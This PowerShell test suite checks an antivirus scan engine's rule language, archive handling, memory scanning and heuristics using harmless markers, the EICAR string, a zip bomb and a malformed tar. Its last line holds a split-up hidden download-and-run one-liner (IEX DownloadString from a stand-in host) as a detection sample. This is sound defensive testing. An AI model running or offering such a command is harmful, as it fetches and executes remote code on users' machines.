#requires -Version 5.1
# Copyright (C) 2026 BMJ Software
# YUMRAM is free software under the GNU GPL v3 or later (SPDX: GPL-3.0-or-later). See LICENSE. No warranty.
# 5.27.6: YUMRAM's own scan engine - rule language, hashes, zip archives, folder scan, no false alarm on Windows files.
# Uses harmless marker strings (the EICAR test file only in memory: Defender would remove it from disk).
$ErrorActionPreference='Stop'
Set-StrictMode -Version Latest
$repoRoot=Split-Path -Parent $PSScriptRoot
function Assert-That([bool]$Condition,[string]$Message){ if(-not $Condition){ throw "FAIL: $Message" } }
. (Join-Path $repoRoot 'App\Bootstrap.ps1'); Initialize-YumConfig
$e=Initialize-YumScanEngine -Force
Assert-That ($e.RuleCount -ge 2) 'The built-in EICAR rule and YUMRAM''s own rules load.'
$eicar='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
Assert-That (@($e.ScanBytes('eicar.com',[Text.Encoding]::ASCII.GetBytes($eicar)) | Where-Object { $_.Threat -eq 'EICAR_Test_File' }).Count -eq 1) 'The EICAR test file is found.'
Assert-That (@($e.ScanBytes('eicar.txt',[Text.Encoding]::ASCII.GetBytes('x'+$eicar))).Count -eq 0) 'EICAR is only EICAR at offset 0.'

$t=New-Object YumScan.Engine
$t.LoadRulesText(@'
import "pe"
rule HexJump { strings: $h = { 4D 5A ?? 00 [2-6] 50 45 ( 00 | 01 ) 00 } condition: $h at 0 }
rule Words { strings: $a = "evil" nocase fullword $b = "payload" wide condition: all of them and filesize < 1KB }
rule Counts { strings: $x = "AAAA" condition: #x >= 3 and @x[1] == 0 }
rule ReadI { condition: uint16(0) == 0x5A4D and uint32be(4) == 0x50450001 }
rule Rx { strings: $r = /https?:\/\/[a-z]+\.example\.com\/gate\.php/ condition: $r }
private rule Base { strings: $m = "YUMRAM-ZIP-MARKER-7f3a" condition: $m }
rule Ref { condition: Base and not Counts }
rule PeMod { condition: pe.version_info["CompanyName"] == "x" }
rule Some { strings: $a1 = "one" $a2 = "two" $a3 = "three" condition: 2 of ($a*) }
rule Nib { strings: $n = { 4? 5A 90 } condition: $n }
'@,'test.yar')
Assert-That ($t.RuleCount -eq 10 -and $t.Report.Skipped -eq 1) ("9 test rules + EICAR load; a rule using a feature not built yet (pe.version_info) is skipped, not guessed ({0} loaded, {1} skipped)." -f $t.RuleCount,$t.Report.Skipped)
function Find-Threat([byte[]]$Bytes){ return @($t.ScanBytes('x',$Bytes) | ForEach-Object { $_.Threat }) }
$a=[Text.Encoding]::ASCII; $u=[Text.Encoding]::Unicode
Assert-That ((Find-Threat ([byte[]](0x4D,0x5A,0x90,0x00,1,2,3,0x50,0x45,0x01,0x00))) -contains 'HexJump') 'Hex: wildcard, jump and alternative.'
Assert-That (-not ((Find-Threat ([byte[]](0x4D,0x5A,0x90,0x00,0x50,0x45,0x00,0x01,0x00))) -contains 'HexJump')) 'Hex: a jump shorter than allowed does not match.'
Assert-That ((Find-Threat ([byte[]](0x4D,0x5A,0x90,0x00,0x50,0x45,0x00,0x01,0x00))) -contains 'ReadI') 'uint16 / uint32be reads.'
Assert-That ((Find-Threat ($a.GetBytes('the EVIL thing ')+$u.GetBytes('payload'))) -contains 'Words') 'nocase, fullword and wide strings.'
Assert-That (-not ((Find-Threat ($a.GetBytes('devilish ')+$u.GetBytes('payload'))) -contains 'Words')) 'fullword: part of a longer word does not count.'
Assert-That ((Find-Threat ($a.GetBytes('AAAAxxAAAAyyAAAA'))) -contains 'Counts') 'String counts and offsets.'
Assert-That ((Find-Threat ($a.GetBytes('get http://bad.example.com/gate.php now'))) -contains 'Rx') 'Regex strings.'
Assert-That ((Find-Threat ($a.GetBytes('one and three'))) -contains 'Some') '"2 of ($a*)".'
Assert-That ((Find-Threat ([byte[]](0x47,0x5A,0x90))) -contains 'Nib') 'Nibble wildcards.'
$hit=@($t.ScanBytes('m',$a.GetBytes('..YUMRAM-ZIP-MARKER-7f3a..')))
Assert-That ((@($hit | ForEach-Object { $_.Threat }) -contains 'Ref') -and -not (@($hit | ForEach-Object { $_.Threat }) -contains 'Base')) 'Private rules work through references and are never reported themselves.'
Assert-That (@(Find-Threat ($a.GetBytes('hello world'))).Count -eq 0) 'A clean file matches nothing.'

# pe / math / hash modules, loops and "undefined" on files that are not programs.
$m=New-Object YumScan.Engine
$m.LoadRulesText(@'
import "pe"
import "math"
rule IsPe { condition: pe.is_pe and pe.number_of_sections >= 3 and pe.entry_point > 0 }
rule Dll { condition: pe.is_dll() }
rule TextSec { condition: for any section in pe.sections : ( section.name == ".text" and section.raw_data_size > 0 ) }
rule TextIdx { condition: for any i in (0..pe.number_of_sections - 1) : ( pe.sections[i].name startswith ".te" ) }
rule Ent { condition: math.entropy(0, filesize) > 2.5 }
rule ForOf { strings: $a = "This program" $b = "cannot be run" condition: for all of ($a, $b) : ( $ in (0..512) ) }
rule NotPe { condition: not pe.is_pe }
rule UndefOr { condition: pe.number_of_sections > 100 or filesize > 10 }
rule UndefAlone { condition: pe.number_of_sections > 0 }
'@,'mod.yar')
Assert-That ($m.Report.Skipped -eq 0) ('Module rules load: ' + ($m.Report.Problems -join '; '))
$k=@($m.ScanFile((Join-Path $env:windir 'System32\kernel32.dll')) | ForEach-Object { $_.Threat })
foreach($want in 'IsPe','Dll','TextSec','TextIdx','Ent','ForOf','UndefOr','UndefAlone'){ Assert-That ($k -contains $want) ("kernel32.dll: rule {0} (got {1})." -f $want,($k -join ',')) }
Assert-That (-not ($k -contains 'NotPe')) 'kernel32.dll is a program.'
$w=@($m.ScanFile((Join-Path $env:windir 'win.ini')) | ForEach-Object { $_.Threat })
Assert-That (($w -contains 'NotPe') -and ($w -contains 'UndefOr') -and -not ($w -contains 'UndefAlone') -and -not ($w -contains 'IsPe')) ("win.ini: pe.* is undefined, 'or' still works (got {0})." -f ($w -join ','))

$box=Join-Path $env:TEMP ('yumscan-'+[guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $box | Out-Null
# 5.27.9: "$a at @b[1] + 16" means at (@b[1] + 16) - it was read as (at @b[1]) + 16, always true (a false alarm on any file).
$ar=New-Object YumScan.Engine; $ar.LoadRulesText('rule AtSum { strings: $crc = { 32 56 27 e2 } $name = "iden.doc" condition: $name at @crc [ 1 ] + 16 }','at.yar')
function Test-AtSum([bool]$Crc,[bool]$Name){ $b=New-Object byte[] 4096; if($Crc){ ([byte[]](0x32,0x56,0x27,0xe2)).CopyTo($b,100) }; if($Name){ $a.GetBytes('iden.doc').CopyTo($b,116) }; return (@($ar.ScanBytes('x',$b)).Count -eq 1) }
Assert-That ((Test-AtSum $true $true) -and -not (Test-AtSum $true $false) -and -not (Test-AtSum $false $true) -and -not (Test-AtSum $false $false)) '"at" takes the whole sum: the rule matches only with both strings in place.'
# 5.27.9: long runs of one byte (zeros) and 2-3 byte pieces no longer make big files slow - and nothing at a run's edge is missed.
$zr=New-Object YumScan.Engine; $zr.LoadRulesText('rule ZeroEdge { strings: $z = { 00 00 00 00 41 42 43 44 } condition: $z } rule ShortPiece { strings: $s = { 51 7A 52 } condition: $s }','z.yar')
$zb=New-Object byte[] (16MB); $a.GetBytes('ABCD').CopyTo($zb,8MB); ([byte[]](0x51,0x7A,0x52)).CopyTo($zb,12MB)
$sw=[Diagnostics.Stopwatch]::StartNew(); $zh=@($zr.ScanBytes('z.bin',$zb) | ForEach-Object { $_.Threat })
Assert-That (($zh -contains 'ZeroEdge') -and ($zh -contains 'ShortPiece')) ('A string at the end of a long zero run and a 3-byte piece are found (got: {0}).' -f ($zh -join ', '))
Assert-That ($sw.Elapsed.TotalSeconds -lt 6) ('16 MB of zeros scans in seconds ({0:N1} s; it took 21 s).' -f $sw.Elapsed.TotalSeconds)
# 5.27.9: pattern (regex) strings run only around where their literal piece turned up - a match that runs past that window is still found.
$wr=New-Object YumScan.Engine; $wr.LoadRulesText('rule RxNear { strings: $r = /EVILPIECE[a-z]{3}\d{3}/ condition: $r } rule RxLong { strings: $r = /[a-z]+QQQMARKQQQ/ condition: $r } rule RxNot { strings: $r = /NOPEPIECE\d{5}/ condition: $r }','w.yar')
$wb=New-Object byte[] (1MB); (New-Object Random 3).NextBytes($wb); $a.GetBytes('EVILPIECEabc123').CopyTo($wb,600KB)
$a.GetBytes(('q' * 9000) + 'QQQMARKQQQ').CopyTo($wb,200KB); $a.GetBytes('NOPEPIECE12x45').CopyTo($wb,900KB)
$wh=@($wr.ScanBytes('w.bin',$wb) | ForEach-Object { $_.Threat })
Assert-That (($wh -contains 'RxNear') -and ($wh -contains 'RxLong') -and -not ($wh -contains 'RxNot')) ('Pattern strings are found near their piece, a 9 KB-long match too, and a near miss is not (got: {0}).' -f ($wh -join ', '))
# 5.28.8 (GitHub #35): a regex with no 4-character literal ran over every file (one was half of a whole-PC scan's pattern
# time); now only files holding one of its 2-3 character literals are searched, near them. It must find exactly what the
# whole-file search finds: matches at the start, middle, near a window edge and the end, plain and UTF-16, case-folded,
# 9 KB long, and none when the literal is missing.
$sx=New-Object YumScan.Engine; $sx.LoadRulesText(@'
rule ShortFmt { strings: $r = /\b\w+(:|\s-+>)\s%s(:%d)?\s\t(\w+)?:\s%s\s\t(\w+)?:\s%s/ condition: $r }
rule ShortPy { strings: $r = /(\.py$|\.pyc$|\.pyd$|Python)/ condition: $r }
rule ShortApp { strings: $r = /%([Aa]pp[Dd]ata|APPDATA)%\\[A-Za-z0-9_\-]{1,20}\.[a-zA-Z0-9]{1,4}[^\\]/ condition: $r }
rule ShortWide { strings: $r = /\w%s\w\d\d/ wide ascii condition: $r }
rule ShortCase { strings: $r = /\d%S\d\d/ nocase condition: $r }
rule ShortLong { strings: $r = /[a-z]+%q/ condition: $r }
'@,'short.yar')
Assert-That ($sx.ShortLiteralRegexCount -eq 6) ('Each of the 6 regexes gets its short literals (got {0}).' -f $sx.ShortLiteralRegexCount)
$u=[Text.Encoding]::Unicode
$cases=@(@('ShortFmt',$a.GetBytes("user: %s `t: %s `t: %s")),@('ShortApp',$a.GetBytes('%AppData%\evil_1.exe!')),@('ShortWide',$u.GetBytes('ab%sZ42')),
         @('ShortWide',$a.GetBytes('ab%sZ42')),@('ShortCase',$a.GetBytes('7%S42')),@('ShortLong',$a.GetBytes(('k' * 9000) + '%q')),@('ShortPy',$a.GetBytes('use Python here')))
foreach($c in $cases){
    foreach($at in 0,30000,(4096-3),(65536-$c[1].Length)){
        $sb=New-Object byte[] (64KB); for($q=0;$q -lt $sb.Length;$q++){ $sb[$q]=[byte](0x41+($q % 23)) }
        [Array]::Copy($c[1],0,$sb,$at,$c[1].Length)
        $sx.UseShortLiterals=$true; $h1=@($sx.ScanBytes('s.bin',$sb) | ForEach-Object { $_.Threat } | Sort-Object)
        $sx.UseShortLiterals=$false; $h0=@($sx.ScanBytes('s.bin',$sb) | ForEach-Object { $_.Threat } | Sort-Object)
        Assert-That (($h1 -contains $c[0]) -and (($h1 -join ',') -eq ($h0 -join ','))) ('{0} at {1}: found with short literals ({2}) as without ({3}).' -f $c[0],$at,($h1 -join ','),($h0 -join ','))
        $mm=@($sx.ShortLiteralMismatches($sb)); Assert-That ($mm.Count -eq 0) ('{0} at {1}: no regex differs ({2}).' -f $c[0],$at,($mm -join '; '))
    }
}
$sx.UseShortLiterals=$true; $nb=New-Object byte[] (64KB); for($q=0;$q -lt $nb.Length;$q++){ $nb[$q]=[byte](0x61+($q % 26)) }; $a.GetBytes('user: %t ').CopyTo($nb,100)
Assert-That (@($sx.ScanBytes('n.bin',$nb)).Count -eq 0) 'Without the short literals nothing is found.'
# 5.28.3 (user: "6 found ... its not virus"): copies of YUMRAM's own source (its licence header first) are not checked by
# the pattern rules - an old test with a pretend miner config was reported; and a file named on its own honours skipped folders.
$sr=New-Object YumScan.Engine; $sr.LoadRulesText('rule PoolWord { strings: $p = "stratum+tcp://" condition: $p }','p.yar')
$body="`$cfg='{ ""url"": ""stratum+tcp://pool.example:3333"" }'`n"
$own=$a.GetBytes("#requires -Version 5.1`n# Copyright (C) 2026 BMJ Software`n# YUMRAM is free software under the GNU GPL v3 or later (SPDX: GPL-3.0-or-later). See LICENSE. No warranty.`n"+$body)
# 5.28.4 (user: "can we make full scan fast"): several workers at once, and a clean-file memory - an unchanged clean file
# is not read again; a changed file, or another threat database (stamp), is.
$ce=New-Object YumScan.Engine; $ce.LoadRulesText('rule PoolWord2 { strings: $p = "stratum+tcp://" condition: $p }','p.yar')
$cd=Join-Path $env:TEMP ('yum-clean-'+[guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $cd | Out-Null
try{
    1..40 | ForEach-Object { [IO.File]::WriteAllText((Join-Path $cd "ok$_.txt"),"plain text $_") }
    $bad=Join-Path $cd 'bad.txt'; [IO.File]::WriteAllText($bad,'x stratum+tcp://pool.example:3333')
    $cf=Join-Path $cd 'clean.bin'
    $mk={ [hashtable]::Synchronized(@{Files=0;Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))}) }
    $ce.LoadCleanCache($cf,'s1'); $s1=& $mk; $ce.ScanTree([string[]]@($cd),$s1,[string[]]@()); $ce.SaveCleanCache($cf)
    Assert-That ([int]$s1.Files -eq 41 -and @($s1.Found).Count -eq 1 -and $ce.CleanSkipped -eq 0) ('First scan reads every file on several workers: {0} files, {1} found.' -f $s1.Files,@($s1.Found).Count)
    $ce.LoadCleanCache($cf,'s1'); $s2=& $mk; $ce.ScanTree([string[]]@($cd),$s2,[string[]]@())
    Assert-That ($ce.CleanSkipped -eq 40 -and @($s2.Found).Count -eq 1) ('Second scan skips the 40 unchanged clean files, still finds the bad one (skipped {0}).' -f $ce.CleanSkipped)
    [IO.File]::WriteAllText((Join-Path $cd 'ok1.txt'),'now stratum+tcp://changed.example:1')
    $s3=& $mk; $ce.ScanTree([string[]]@($cd),$s3,[string[]]@())
    Assert-That (@($s3.Found).Count -eq 2) 'A clean file that changed is read again and its new content found.'
    $ce.LoadCleanCache($cf,'s2'); $s4=& $mk; $ce.ScanTree([string[]]@($cd),$s4,[string[]]@())
    Assert-That ($ce.CleanSkipped -eq 0) 'A new threat database (stamp) reads every file again.'
    $s5=& $mk; $s5.Cancel=$true; $ce.ScanTree([string[]]@($cd),$s5,[string[]]@()); Assert-That ([int]$s5.Files -eq 0) 'Stop works before any file.'
    $ce.ForgetCleanCache()
}finally{ Remove-Item -LiteralPath $cd -Recurse -Force -ErrorAction SilentlyContinue }
# 5.28.5: written here, inside the block that removes them (a failed earlier step once left one in %TEMP%).
$xd=$null; $fo=$null; $fx=$null
try{
    $fo=Join-Path $env:TEMP ('yum-own-'+[guid]::NewGuid().ToString('N')); [IO.File]::WriteAllBytes($fo,$own)
    $fx=Join-Path $env:TEMP ('yum-other-'+[guid]::NewGuid().ToString('N')); [IO.File]::WriteAllBytes($fx,$a.GetBytes("# some script`n"+$body))
    Assert-That (@($sr.ScanFile($fo)).Count -eq 0) 'A copy of YUMRAM''s own source (licence header first) is not flagged by the pattern rules.'
    Assert-That (@($sr.ScanFile($fx)).Count -eq 1) 'The same text without YUMRAM''s header is still found.'
    $xd=Join-Path $env:TEMP ('yum-skip-'+[guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $xd | Out-Null; $xf=Join-Path $xd 'inner.txt'; [IO.File]::WriteAllBytes($xf,$a.GetBytes("# some script`n"+$body))
    $xs=[hashtable]::Synchronized(@{Files=0;Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))})
    $sr.ScanTree([string[]]@($xf),$xs,[string[]]@($xd)); Assert-That (@($xs.Found).Count -eq 0) 'A file named on its own inside a skipped folder is skipped.'
    $sr.ScanTree([string[]]@($xf),$xs,[string[]]@()); Assert-That (@($xs.Found).Count -eq 1) 'The same file is found when its folder is not skipped.'
}finally{ foreach($q in @($fo,$fx)){ if($q){ Remove-Item -LiteralPath $q -Force -ErrorAction SilentlyContinue } }; if($xd){ Remove-Item -LiteralPath $xd -Recurse -Force -ErrorAction SilentlyContinue } }
try{
    # Hash layer.
    $f1=Join-Path $box 'sample.bin'; [IO.File]::WriteAllText($f1,'YUMRAM hash-layer test file')
    $sha=(Get-FileHash -LiteralPath $f1 -Algorithm SHA256).Hash.ToLowerInvariant()
    $hf=Join-Path $box 'test.hsb'; [IO.File]::WriteAllLines($hf,[string[]]@(('{0}:*:YUMRAM.Test.Hash:73' -f $sha)))
    $t.LoadHashFile($hf)
    Assert-That (@($t.ScanFile($f1) | Where-Object { $_.Threat -eq 'YUMRAM.Test.Hash' -and $_.Layer -eq 'hash' }).Count -eq 1) 'A file whose SHA-256 is listed is found.'
    # Zip layer.
    Add-Type -AssemblyName System.IO.Compression,System.IO.Compression.FileSystem
    $zd=Join-Path $box 'z'; New-Item -ItemType Directory $zd | Out-Null; [IO.File]::WriteAllText((Join-Path $zd 'inner.txt'),'..YUMRAM-ZIP-MARKER-7f3a..')
    $zip=Join-Path $box 'pack.zip'; [IO.Compression.ZipFile]::CreateFromDirectory($zd,$zip)
    $zh=@($t.ScanFile($zip))
    Assert-That (@($zh | Where-Object { $_.Threat -eq 'Ref' -and $_.Path -like '*pack.zip>inner.txt' }).Count -eq 1) 'A file inside a zip is found and named.'
    # 5.27.9: more containers - archives inside archives (3 deep, not 4), gzip, tar, .tgz and ISO disk images.
    function New-TestZip([string]$Path,[string]$Name,[byte[]]$Bytes){ $fs=[IO.File]::Create($Path); try{ $za=New-Object IO.Compression.ZipArchive($fs,[IO.Compression.ZipArchiveMode]::Create); $es=$za.CreateEntry($Name).Open(); $es.Write($Bytes,0,$Bytes.Length); $es.Dispose(); $za.Dispose() }finally{ $fs.Dispose() } }
    function ConvertTo-TestGzip([byte[]]$Bytes){ $ms=New-Object IO.MemoryStream; $gz=New-Object IO.Compression.GZipStream($ms,[IO.Compression.CompressionMode]::Compress); $gz.Write($Bytes,0,$Bytes.Length); $gz.Dispose(); return $ms.ToArray() }
    function ConvertTo-TestTar([string]$Name,[byte[]]$Bytes){
        $h=New-Object byte[] 512; $a.GetBytes($Name).CopyTo($h,0); $a.GetBytes('0000644').CopyTo($h,100); $a.GetBytes([Convert]::ToString($Bytes.Length,8).PadLeft(11,'0')).CopyTo($h,124)
        $h[156]=[byte][char]'0'; $a.GetBytes('ustar').CopyTo($h,257); for($i=148;$i -lt 156;$i++){ $h[$i]=32 }; $sum=0; foreach($b in $h){ $sum+=$b }; $a.GetBytes([Convert]::ToString($sum,8).PadLeft(6,'0')).CopyTo($h,148)
        $pad=[int]([math]::Ceiling($Bytes.Length/512)*512); $o=New-Object byte[] (512+$pad+1024); $h.CopyTo($o,0); $Bytes.CopyTo($o,512); return $o
    }
    function New-TestIsoRecord([long]$Lba,[long]$Size,[int]$Flags,[byte[]]$Name){ $l=33+$Name.Length; if($l % 2){ $l++ }; $r=New-Object byte[] $l; $r[0]=$l; [BitConverter]::GetBytes([uint32]$Lba).CopyTo($r,2); [BitConverter]::GetBytes([uint32]$Size).CopyTo($r,10); $r[25]=$Flags; $r[32]=$Name.Length; $Name.CopyTo($r,33); return ,$r }
    function ConvertTo-TestIso([byte[]]$Bytes){
        $S=2048; $img=New-Object byte[] ($S*21); $cd=$a.GetBytes('CD001')
        $img[16*$S]=1; $cd.CopyTo($img,16*$S+1); $img[16*$S+6]=1; (New-TestIsoRecord 18 $S 2 ([byte[]]@(0))).CopyTo($img,16*$S+156)
        $img[17*$S]=255; $cd.CopyTo($img,17*$S+1); $img[17*$S+6]=1
        $p=18*$S; foreach($r in @((New-TestIsoRecord 18 $S 2 ([byte[]]@(0))),(New-TestIsoRecord 18 $S 2 ([byte[]]@(1))),(New-TestIsoRecord 19 $S 2 $a.GetBytes('DOCS')))){ $r.CopyTo($img,$p); $p+=$r.Length }
        $p=19*$S; foreach($r in @((New-TestIsoRecord 19 $S 2 ([byte[]]@(0))),(New-TestIsoRecord 18 $S 2 ([byte[]]@(1))),(New-TestIsoRecord 20 $Bytes.Length 0 $a.GetBytes('INNER.TXT;1')))){ $r.CopyTo($img,$p); $p+=$r.Length }
        $Bytes.CopyTo($img,20*$S); return $img
    }
    $mk=$a.GetBytes('..YUMRAM-ZIP-MARKER-7f3a..')
    function Test-Found([string]$File,[string]$Like){ return (@($t.ScanFile($File) | Where-Object { $_.Threat -eq 'Ref' -and $_.Path -like $Like }).Count -eq 1) }
    $l1=Join-Path $box 'l1.zip'; New-TestZip $l1 'inner.txt' $mk
    $l2=Join-Path $box 'l2.zip'; New-TestZip $l2 'l1.zip' ([IO.File]::ReadAllBytes($l1))
    $l3=Join-Path $box 'l3.zip'; New-TestZip $l3 'l2.zip' ([IO.File]::ReadAllBytes($l2))
    $l4=Join-Path $box 'l4.zip'; New-TestZip $l4 'l3.zip' ([IO.File]::ReadAllBytes($l3))
    Assert-That (Test-Found $l3 '*l3.zip>l2.zip>l1.zip>inner.txt') 'A file three archives deep is found and named.'
    Assert-That (-not (Test-Found $l4 '*')) 'Four archives deep is past the limit (zip bombs nest).'
    $gzf=Join-Path $box 'note.txt.gz'; [IO.File]::WriteAllBytes($gzf,(ConvertTo-TestGzip $mk))
    Assert-That (Test-Found $gzf '*note.txt.gz>note.txt') 'A file inside a .gz is found.'
    # A tar is not packed (its text is scanned as it is): the fingerprint layer shows the files inside are opened.
    function Test-HashFound([string]$File,[string]$Like){ return (@($t.ScanFile($File) | Where-Object { $_.Threat -eq 'YUMRAM.Test.Hash' -and $_.Path -like $Like }).Count -eq 1) }
    $tar=ConvertTo-TestTar 'docs/inner.txt' $a.GetBytes('YUMRAM hash-layer test file'); $tf=Join-Path $box 'bundle.tar'; [IO.File]::WriteAllBytes($tf,$tar)
    Assert-That (Test-HashFound $tf '*bundle.tar>docs/inner.txt') 'A file inside a .tar is found.'
    # 5.28.5: a crafted size (octal 37777777000 -> -512 as int) made the tar loop spin forever. It must end at once.
    $evil=ConvertTo-TestTar 'docs/inner.txt' $a.GetBytes('x'); $a.GetBytes('37777777000').CopyTo($evil,124)
    $ef=Join-Path $box 'evil.tar'; [IO.File]::WriteAllBytes($ef,$evil)
    $sw=[Diagnostics.Stopwatch]::StartNew(); [void]@($t.ScanFile($ef)); $sw.Stop()
    Assert-That ($sw.ElapsedMilliseconds -lt 10000) ('A tar with a crafted size ends (took {0} ms).' -f $sw.ElapsedMilliseconds)
    $tgz=Join-Path $box 'bundle.tgz'; [IO.File]::WriteAllBytes($tgz,(ConvertTo-TestGzip $tar))
    Assert-That (Test-HashFound $tgz '*bundle.tgz>bundle>docs/inner.txt') 'A file inside a .tgz is found.'
    $iso=Join-Path $box 'image.iso'; [IO.File]::WriteAllBytes($iso,(ConvertTo-TestIso $a.GetBytes('YUMRAM hash-layer test file')))
    Assert-That (Test-HashFound $iso '*image.iso>DOCS/INNER.TXT') 'A file inside an ISO disk image (in a folder) is found.'
    $iz=Join-Path $box 'image-in.zip'; New-TestZip $iz 'invoice.img' (ConvertTo-TestIso $a.GetBytes('YUMRAM hash-layer test file'))
    Assert-That (Test-HashFound $iz '*image-in.zip>invoice.img>DOCS/INNER.TXT') 'A disk image inside a zip is opened too.'
    $bomb=Join-Path $box 'bomb.gz'; [IO.File]::WriteAllBytes($bomb,(ConvertTo-TestGzip (New-Object byte[] (48MB))))
    $sw=[Diagnostics.Stopwatch]::StartNew(); [void]$t.ScanFile($bomb); Assert-That ($sw.Elapsed.TotalSeconds -lt 20) ('A gzip that unpacks to more than the limit stops early ({0:N1} s).' -f $sw.Elapsed.TotalSeconds)
    [IO.File]::WriteAllBytes((Join-Path $box 'broken.iso'),[byte[]]((ConvertTo-TestIso $mk)[0..40000])); [void]$t.ScanFile((Join-Path $box 'broken.iso'))   # cut short: no crash
    # Folder scan with progress.
    $sh=[hashtable]::Synchronized(@{Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))})
    $t.ScanTree([string[]]@($box),$sh,[string[]]@())
    Assert-That ([int]$sh.Files -ge 4 -and @($sh.Found).Count -ge 7) ("Folder scan counts files and collects finds ({0} files, {1} found)." -f $sh.Files,@($sh.Found).Count)
}finally{ Remove-Item -LiteralPath $box -Recurse -Force -ErrorAction SilentlyContinue }


# 5.27.9: memory of running programs - code in private executable memory is checked; ordinary data is not (it holds
# every word a program has read, e.g. YUMRAM's own rules), and YUMRAM never checks itself.
function Start-YumMemChild([int]$Protect){
    $c=@'
Add-Type -Name M -Namespace W -MemberDefinition '[DllImport("kernel32.dll")] public static extern System.IntPtr VirtualAlloc(System.IntPtr a, System.IntPtr s, uint t, uint p);'
$p=[W.M]::VirtualAlloc([IntPtr]::Zero,[IntPtr]65536,0x3000,PROTECT)
$m=[Text.Encoding]::ASCII.GetBytes('..YUMRAM-ZIP-'+'MARKER-7f3a..'); [Runtime.InteropServices.Marshal]::Copy($m,0,[IntPtr]($p.ToInt64()+4096),$m.Length)
Start-Sleep -Seconds 60
'@.Replace('PROTECT',('0x{0:X}' -f $Protect))
    return Start-Process powershell.exe -ArgumentList '-NoProfile','-EncodedCommand',([Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($c))) -WindowStyle Hidden -PassThru
}
$cx=Start-YumMemChild 0x40; $cd=Start-YumMemChild 0x04
try{
    $hx=@(); $end=(Get-Date).AddSeconds(25)
    while((Get-Date) -lt $end -and -not $hx.Count){ Start-Sleep -Milliseconds 500; $hx=@($t.ScanProcessMemory($cx.Id,'child-x') | Where-Object { $_.Threat -eq 'Ref' }) }
    Assert-That ($hx.Count -eq 1 -and $hx[0].Layer -eq 'memory' -and $hx[0].Detail -match 'memory of process') 'Malware code in a running program''s memory is found.'
    Assert-That (@($t.ScanProcessMemory($cd.Id,'child-d') | Where-Object { $_.Threat -eq 'Ref' }).Count -eq 0) 'The same words in ordinary data memory are not reported.'
    Assert-That (@($t.ScanProcessMemory(999999,'gone')).Count -eq 0) 'A program that is gone is skipped.'
    $sw=[Diagnostics.Stopwatch]::StartNew(); $all=@($t.ScanMemory([hashtable]::Synchronized(@{Cancel=$false})))
    Assert-That (@($all | Where-Object { $_.Path -match "\(PID $PID\)" }).Count -eq 0) 'YUMRAM never checks its own memory.'
    $mine=@($all | Where-Object { $_.Path -match "\(PID $($cx.Id)\)" }); $refs=@($mine | Where-Object { $_.Threat -eq 'Ref' })
    Assert-That ($refs.Count -ge 1) ('The whole-PC memory check finds it too ({0} programs in {1:N1} s; {2} find(s) for it: {3}).' -f $t.MemoryProcesses,$sw.Elapsed.TotalSeconds,$mine.Count,(($mine | ForEach-Object { [string]$_.Threat }) -join ','))
}finally{ foreach($c in $cx,$cd){ try{ $c.Kill() }catch{} } }
# Heuristics (layer 4). Samples live only in memory and their words are split, so nothing on disk looks like malware.
$hz=New-Object YumScan.Engine; $A=[Text.Encoding]::ASCII; $ps='pow'+'ershell'; $mz=[byte[]](@(0x4D,0x5A)+(,0)*200)
function Get-HeurThreat([string]$Name,[byte[]]$Bytes){ $h=@($hz.ScanBytes($Name,$Bytes) | Where-Object { $_.Layer -eq 'heuristic' }); if($h.Count){ $h[0].Threat }else{ '' } }
Assert-That ((Get-HeurThreat 'invoice.pdf.exe' $mz) -eq 'Heuristic.NameTrick.DoubleExtension') 'A program named like a document is suspicious.'
Assert-That ((Get-HeurThreat ('photo'+[char]0x202E+'gpj.exe') $mz) -eq 'Heuristic.NameTrick.RightToLeft') 'A right-to-left trick in a file name is suspicious.'
Assert-That ((Get-HeurThreat 'invoice.pdf.txt' $A.GetBytes('text')) -eq '') 'A plain text file with a dotted name is not.'
# 5.28.5 (user: "our virus scanner said found 100" on a clean PC): a library file in node_modules named like
# "Iterator.zip.js" is not a name trick; the same kind of name in Downloads still is.
$js=$A.GetBytes('module.exports = 1;')
Assert-That ((Get-HeurThreat 'C:\p\web\node_modules\es-iterator-helpers\test\Iterator.zip.js' $js) -eq '') 'A library file in node_modules is not a name trick.'
Assert-That ((Get-HeurThreat 'C:\Users\u\Downloads\invoice.pdf.js' $js) -eq 'Heuristic.NameTrick.DoubleExtension') 'invoice.pdf.js in Downloads is still a name trick.'
# A copy of YUMRAM's threat database elsewhere (a backup, an older download) is data: not counted. A zip with the same
# name that holds a program is.
$tdx=Join-Path $env:TEMP ('yum-tdb-'+[guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $tdx | Out-Null
try{
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    Assert-That (Test-YumThreatDbCopy -Path (Join-Path $tdx 'yumram-threat-db.json')) 'A threat database copy (json) is recognised.'
    $zd=Join-Path $tdx 'd'; New-Item -ItemType Directory $zd | Out-Null; [IO.File]::WriteAllText((Join-Path $zd 'yumram_a.yar'),'rule x { condition: false }')
    $zok=Join-Path $tdx 'ok\yumram-threat-db.zip'; New-Item -ItemType Directory (Split-Path $zok) | Out-Null; [IO.Compression.ZipFile]::CreateFromDirectory($zd,$zok)
    Assert-That (Test-YumThreatDbCopy -Path ($zok+'>yumram_a.yar')) 'A threat database zip of rule lists is recognised.'
    [IO.File]::WriteAllBytes((Join-Path $zd 'run.exe'),$mz)
    $zbad=Join-Path $tdx 'bad\yumram-threat-db.zip'; New-Item -ItemType Directory (Split-Path $zbad) | Out-Null; [IO.Compression.ZipFile]::CreateFromDirectory($zd,$zbad)
    Assert-That (-not (Test-YumThreatDbCopy -Path $zbad)) 'A zip with that name holding a program is still counted.'
    Assert-That (-not (Test-YumThreatDbCopy -Path (Join-Path $tdx 'notes.json'))) 'Other files are not.'
}finally{ Remove-Item -LiteralPath $tdx -Recurse -Force -ErrorAction SilentlyContinue }
Assert-That ((Get-HeurThreat 'run.bat' $A.GetBytes($ps+' -nop -w hid'+'den -c "IE'+'X (New-Object Net.Web'+'Client).Download'+'String(''http://x.test/a'')"')) -eq 'Heuristic.Suspicious.Script') 'A hidden download-and-run one-liner is suspicious.'
